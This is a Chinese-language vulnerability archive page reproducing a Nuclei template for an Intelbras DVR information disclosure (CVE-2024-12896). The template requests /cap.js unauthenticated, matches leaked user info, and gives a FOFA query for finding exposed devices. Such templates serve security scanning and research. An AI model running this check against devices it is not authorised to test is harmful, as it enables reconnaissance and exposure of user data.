---
title: 'intelbras-dvr-unauth: Intelbras DVR - Unrestricted Access'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Intelbras DVR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/intelbras-dvr-unauth.yaml
biupoc_url: https://poc.biu.life/ti/lh-WM3S6APRWRN0FtrsPBEYeNBIG_DbhpXDimJmliceKIXaotobjnl_HS5ccV0o8W8dSZvR-68aawMFJmUoGCuigpw8d21ipJx-a
references:
- https://s4e.io/tools/intelbras-dvr-unauthenticated-access-scanner
- https://github.com/netsecfish/intelbras_cap_js
- https://nvd.nist.gov/vuln/detail/CVE-2024-12896
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/intelbras-dvr-unauth.yaml
- https://netsecfish.notion.site/IntelBras-IP-Camera-Information-Disclosure-15e6b683e67c80a89f89daf59daa9ea8
---

# intelbras-dvr-unauth: Intelbras DVR - Unrestricted Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lh-WM3S6APRWRN0FtrsPBEYeNBIG_DbhpXDimJmliceKIXaotobjnl_HS5ccV0o8W8dSZvR-68aawMFJmUoGCuigpw8d21ipJx-a) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Intelbras DVR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The HTTP GET request to /cap.js on the server Intelbras DVR reveals several potentially sensitive pieces of information that are not properly protected or encrypted.

## PoC

```yaml
id: intelbras-dvr-unauth

info:
  name: Intelbras DVR - Unrestricted Access
  author: pussycat0x
  severity: low
  description: |
    The HTTP GET request to /cap.js on the server Intelbras DVR reveals several potentially sensitive pieces of information that are not properly protected or encrypted.
  reference:
    - https://github.com/netsecfish/intelbras_cap_js
  metadata:
    verified: true
    max-request: 1
    fofa-query: "body=\"Intelbras\""
  tags: unauth,intelbras,dvr,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cap.js"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "var talkTypes="
          - "var userInfo="
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f2aef5cc42f97446563d8d37858173e723963560971e4fc0a50c6fb84da760350220722314a8d50ed86e707f28e0c8307d0c7f848d15c465db9f3329ff25be3cacfa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_intelbras-dvr-unauth-intelbras-dvr-unrestricted-access.yaml`](../../pocs/2025/2025_intelbras-dvr-unauth-intelbras-dvr-unrestricted-access.yaml)


## 参考链接

- https://s4e.io/tools/intelbras-dvr-unauthenticated-access-scanner
- https://github.com/netsecfish/intelbras_cap_js
- https://nvd.nist.gov/vuln/detail/CVE-2024-12896
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/intelbras-dvr-unauth.yaml
- https://netsecfish.notion.site/IntelBras-IP-Camera-Information-Disclosure-15e6b683e67c80a89f89daf59daa9ea8
